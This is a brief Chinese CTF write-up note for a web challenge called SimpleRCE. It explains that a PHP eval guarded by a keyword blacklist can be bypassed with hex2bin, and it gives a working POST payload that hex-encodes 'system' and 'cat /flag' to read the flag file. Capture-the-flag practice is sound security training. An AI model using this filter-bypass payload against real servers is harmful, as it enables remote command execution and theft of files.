# 20261124 WEB · [Dest0g3 520迎新赛]SimpleRCE

## 题目

- 来源：PCHAL-2026-2853（Easy）
- 题型：WEB

## 信号

WEB eval+超长黑名单str_ireplace,含system/cat/flag但漏hex2bin

## 突破口

POST aaa=hex2bin('73797374656d')(hex2bin('636174202f666c6167'))读/flag

## 弯路 / 陷阱

源码读_POST不是GET,flag前缀CTF2{}

## 沉淀

> 由 `harvest.py` 自动落盘（做题时只记了信号/突破口/陷阱三行）。
> 复核时请补「为什么这样想」，这是本库唯一在意的东西。
